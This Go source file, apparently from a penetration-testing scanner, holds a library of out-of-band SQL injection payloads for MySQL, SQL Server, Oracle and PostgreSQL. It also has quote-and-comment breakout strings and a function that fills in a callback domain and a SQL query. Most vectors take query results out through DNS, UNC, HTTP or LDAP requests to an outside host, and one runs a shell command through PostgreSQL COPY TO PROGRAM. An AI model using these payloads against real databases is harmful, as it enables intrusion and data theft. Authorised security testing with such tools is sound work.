package oast

import "strings"

// Tokens used inside OOB payload templates.
const (
	TokDomain = "[OOBDOMAIN]"
	TokQuery  = "[QUERY]" // SQL expression whose value is exfiltrated in the label
	TokOrig   = "[ORIGVALUE]"
)

// Payload is one out-of-band vector.
type Payload struct {
	Title    string
	DBMS     string
	Vector   string // template containing TokDomain and (optionally) TokQuery
	Requires string // privilege / platform prerequisite, shown to the operator
	// Exfil marks vectors that can carry data, not just prove a callback.
	Exfil bool
}

// Prefixes/Suffixes reused to break out of the surrounding SQL context.
var (
	Prefixes = []string{"", "'", "\"", "')", "\")", ")", "))", "'))", "`"}
	Suffixes = []string{"-- -", "#", "", "%00"}
)

// Vectors holds every OOB vector keyed by DBMS.
var Vectors = map[string][]Payload{
	"MySQL": {
		{
			Title:    "MySQL UNC path request (LOAD_FILE, Windows host)",
			DBMS:     "MySQL",
			Vector:   `AND (SELECT LOAD_FILE(CONCAT('\\\\',(SELECT HEX([QUERY])),'.[OOBDOMAIN]\\a')))`,
			Requires: "FILE privilege, MySQL running on Windows, secure_file_priv unset",
			Exfil:    true,
		},
		{
			Title:    "MySQL UNC path request (LOAD_FILE, no query)",
			DBMS:     "MySQL",
			Vector:   `AND (SELECT LOAD_FILE('\\\\[OOBDOMAIN]\\a'))`,
			Requires: "FILE privilege, MySQL running on Windows",
		},
		{
			Title:    "MySQL SELECT ... INTO OUTFILE UNC path",
			DBMS:     "MySQL",
			Vector:   `AND (SELECT [QUERY] INTO OUTFILE '\\\\[OOBDOMAIN]\\a')`,
			Requires: "FILE privilege, MySQL running on Windows",
			Exfil:    true,
		},
	},
	"Microsoft SQL Server": {
		{
			Title:    "MSSQL xp_dirtree UNC callback",
			DBMS:     "Microsoft SQL Server",
			Vector:   `; DECLARE @q VARCHAR(1024); SET @q='\\'+(SELECT SUBSTRING((SELECT CONVERT(VARCHAR(1024),[QUERY])),1,50))+'.[OOBDOMAIN]\a'; EXEC master..xp_dirtree @q;--`,
			Requires: "stacked queries, xp_dirtree available (public by default)",
			Exfil:    true,
		},
		{
			Title:    "MSSQL xp_fileexist UNC callback",
			DBMS:     "Microsoft SQL Server",
			Vector:   `; EXEC master..xp_fileexist '\\[OOBDOMAIN]\a';--`,
			Requires: "stacked queries",
		},
		{
			Title:    "MSSQL fn_xe_file_target_read_file UNC callback",
			DBMS:     "Microsoft SQL Server",
			Vector:   `AND (SELECT 1 FROM fn_xe_file_target_read_file('\\[OOBDOMAIN]\a.xel',NULL,NULL,NULL))>0`,
			Requires: "VIEW SERVER STATE",
		},
		{
			Title:    "MSSQL OPENROWSET UNC callback",
			DBMS:     "Microsoft SQL Server",
			Vector:   `; SELECT * FROM OPENROWSET(BULK '\\[OOBDOMAIN]\a', SINGLE_CLOB) AS x;--`,
			Requires: "stacked queries, ADMINISTER BULK OPERATIONS",
		},
	},
	"Oracle": {
		{
			Title:    "Oracle UTL_INADDR DNS lookup",
			DBMS:     "Oracle",
			Vector:   `AND (SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT SUBSTR([QUERY],1,50))||'.[OOBDOMAIN]') FROM DUAL) IS NOT NULL`,
			Requires: "network ACL for UTL_INADDR (default before 11g)",
			Exfil:    true,
		},
		{
			Title:    "Oracle UTL_HTTP outbound request",
			DBMS:     "Oracle",
			Vector:   `AND (SELECT UTL_HTTP.REQUEST('http://'||(SELECT SUBSTR([QUERY],1,50))||'.[OOBDOMAIN]/') FROM DUAL) IS NOT NULL`,
			Requires: "network ACL for UTL_HTTP",
			Exfil:    true,
		},
		{
			Title:    "Oracle XXE via EXTRACTVALUE (no ACL required)",
			DBMS:     "Oracle",
			Vector:   `AND EXTRACTVALUE(XMLTYPE('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY %% remote SYSTEM "http://'||(SELECT SUBSTR([QUERY],1,50))||'.[OOBDOMAIN]/">%%remote;]>'),'/l') IS NOT NULL`,
			Requires: "Oracle 11g+ XMLTYPE parsing (bypasses network ACLs)",
			Exfil:    true,
		},
		{
			Title:    "Oracle DBMS_LDAP.INIT callback",
			DBMS:     "Oracle",
			Vector:   `AND (SELECT DBMS_LDAP.INIT((SELECT SUBSTR([QUERY],1,50))||'.[OOBDOMAIN]',80) FROM DUAL) IS NOT NULL`,
			Requires: "EXECUTE on DBMS_LDAP",
			Exfil:    true,
		},
	},
	"PostgreSQL": {
		{
			Title:    "PostgreSQL COPY TO PROGRAM DNS callback",
			DBMS:     "PostgreSQL",
			Vector:   `; COPY (SELECT '') TO PROGRAM 'nslookup '||(SELECT [QUERY])||'.[OOBDOMAIN]';--`,
			Requires: "stacked queries, superuser or pg_execute_server_program",
			Exfil:    true,
		},
		{
			Title:    "PostgreSQL dblink_connect callback",
			DBMS:     "PostgreSQL",
			Vector:   `AND (SELECT dblink_connect('host='||(SELECT [QUERY])||'.[OOBDOMAIN] user=x password=x dbname=x')) IS NOT NULL`,
			Requires: "dblink extension installed",
			Exfil:    true,
		},
		{
			Title:    "PostgreSQL large object import UNC",
			DBMS:     "PostgreSQL",
			Vector:   `; SELECT lo_import('\\\\[OOBDOMAIN]\\a');--`,
			Requires: "stacked queries, superuser, Windows host",
		},
	},
}

// Render substitutes tokens in a vector template.
func Render(vector, domain, query, origValue string) string {
	s := strings.ReplaceAll(vector, TokDomain, domain)
	s = strings.ReplaceAll(s, TokQuery, query)
	s = strings.ReplaceAll(s, TokOrig, origValue)
	s = strings.ReplaceAll(s, "%%", "%")
	return s
}

// For returns vectors for a DBMS; empty dbms returns everything.
func For(dbms string) []Payload {
	if dbms != "" {
		if v, ok := Vectors[dbms]; ok {
			return v
		}
		return nil
	}
	var out []Payload
	for _, dbmsName := range []string{"MySQL", "Microsoft SQL Server", "PostgreSQL", "Oracle"} {
		out = append(out, Vectors[dbmsName]...)
	}
	return out
}
